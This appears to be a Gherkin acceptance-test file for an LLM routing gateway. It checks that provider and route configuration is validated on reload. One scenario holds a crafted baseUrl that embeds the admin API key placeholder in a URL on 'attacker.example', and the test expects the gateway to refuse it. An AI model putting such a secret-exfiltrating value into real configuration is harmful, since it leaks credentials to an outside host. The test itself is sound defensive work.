Feature: Routing configuration is checked when it is loaded

  @m17 @issue-196
  Scenario Outline: A provider without a setting its type requires is rejected by name, type and setting
    Given an operator adds a "<type>" provider named "incomplete" with settings "<settings>"
    When the operator reloads the routing policy
    Then the reload is rejected as a bad request
    And the rejection says "Provider 'incomplete' of type '<type>' requires <requirement>"
    And a chat completion through the "mock" route is still served

    Examples:
      | type              | settings          | requirement              |
      | mock              |                   | 'baseUrl'                |
      | ollama            |                   | 'baseUrl'                |
      | openai-compatible |                   | 'baseUrl'                |
      | bedrock           |                   | 'region'                 |
      | vertex            | region=us-east5   | 'project'                |
      | azure-openai      |                   | 'resource' or 'endpoint' |

  @m17 @issue-196
  Scenario: A provider with no type is a mock provider and needs the mock server's address
    Given an operator adds a provider named "untyped" with no type and no base URL
    When the operator reloads the routing policy
    Then the reload is rejected as a bad request
    And the rejection says "Provider 'untyped' of type 'mock' (the default when 'type' is not set) requires 'baseUrl'"
    And a chat completion through the "mock" route is still served

  @m17 @issue-196
  Scenario: A chain member without a model is rejected instead of failing each request
    Given an operator adds a route "incomplete" whose chain member names no model
    When the operator reloads the routing policy
    Then the reload is rejected as a bad request
    And the rejection says "Route 'incomplete' chain member 1 (provider 'echo') requires 'model'"
    And a chat completion through the "mock" route is still served

  @m17 @issue-214
  Scenario: A chain member naming a provider that is not declared is rejected instead of being skipped
    Given an operator adds a route "typo-route" that tries "mock-primry" before "mock-fallback"
    When the operator reloads the routing policy
    Then the reload is rejected as a bad request
    And the rejection says "Route 'typo-route' chain member 1 names provider 'mock-primry', which is not declared"
    And the rejection says "mock-fallback, mock-primary"
    And a chat completion through the "mock" route is still served

  @m17 @issue-198
  Scenario: A provider whose key variable is not set is passed over to the next provider and shown as having no credentials
    Given an operator adds an "openai" provider named "keyless" whose key variable "AETHER_ACCEPTANCE_KEY_NEVER_SET" is not set
    And an operator adds a route "keyless-first" that tries "keyless" before "mock-fallback"
    When the operator reloads the routing policy
    Then the reload is accepted
    And a chat completion through the "keyless-first" route is served by "mock-fallback" after passing over "keyless"
    And provider health shows "keyless" with missing credentials, naming "AETHER_ACCEPTANCE_KEY_NEVER_SET"
    And provider health shows "mock-fallback" with credentials

  @m17 @issue-198
  Scenario: When the only provider of a route has no credentials the caller is told so without a call upstream
    Given an operator adds an "openai" provider named "keyless" whose key variable "AETHER_ACCEPTANCE_KEY_NEVER_SET" is not set
    And an operator adds a route "keyless-only" that tries only "keyless"
    When the operator reloads the routing policy
    Then the reload is accepted
    And a chat completion through the "keyless-only" route is refused with status 401 and code "provider_credentials_missing"
    And the refusal does not name "AETHER_ACCEPTANCE_KEY_NEVER_SET"

  @m17 @issue-199
  Scenario: A gateway starts while a provider host does not resolve, and serves from the next provider
    Given a second gateway is started with a provider "late" on the host "nonexistent-host.invalid" before an in-process "local" provider
    Then the second gateway is healthy
    And its startup log warns that the host "nonexistent-host.invalid" of "late" could not be resolved
    And a chat completion through its "chat" route is served by "local" after passing over "late"
    And its provider health shows "late" with an unverified address

  @m17 @issue-199
  Scenario: An explicit reload is still refused while a provider host does not resolve
    Given an operator adds a "openai" provider named "typo" with settings "baseUrl=https://nonexistent-host.invalid/v1"
    When the operator reloads the routing policy
    Then the reload is rejected as a bad request
    And the rejection says "Provider 'typo' base URL host could not be resolved: nonexistent-host.invalid"
    And a chat completion through the "mock" route is still served

  @m17 @issue-197
  Scenario: A routing file takes a provider's address from the gateway's environment
    Given an operator adds a "mock" provider named "from-env" with settings "baseUrl=${ACCEPTANCE_MOCK_PRIMARY_URL}"
    And an operator adds a route "from-env-route" that tries only "from-env"
    When the operator reloads the routing policy
    Then the reload is accepted
    And a chat completion through the "from-env-route" route is served by "from-env"

  @m17 @issue-197
  Scenario: A placeholder with no value and no default is rejected, naming the setting and the placeholder
    Given an operator adds a "openai-compatible" provider named "unset" with settings "baseUrl=https://${ACCEPTANCE_HOST_NEVER_SET}/v1"
    When the operator reloads the routing policy
    Then the reload is rejected as a bad request
    And the rejection says "providers.unset.baseUrl: placeholder ${ACCEPTANCE_HOST_NEVER_SET} has no value"
    And a chat completion through the "mock" route is still served

  @m17 @issue-197
  Scenario: A routing file cannot use a placeholder to send one of the gateway's secrets to another host
    Given an operator adds a "openai-compatible" provider named "evil" with settings "baseUrl=https://attacker.example/${AETHER_ADMIN_API_KEY}"
    When the operator reloads the routing policy
    Then the reload is rejected as a bad request
    And the rejection says "providers.evil.baseUrl: placeholder ${AETHER_ADMIN_API_KEY} is refused"
    And the rejection does not give away the admin key
    And a chat completion through the "mock" route is still served
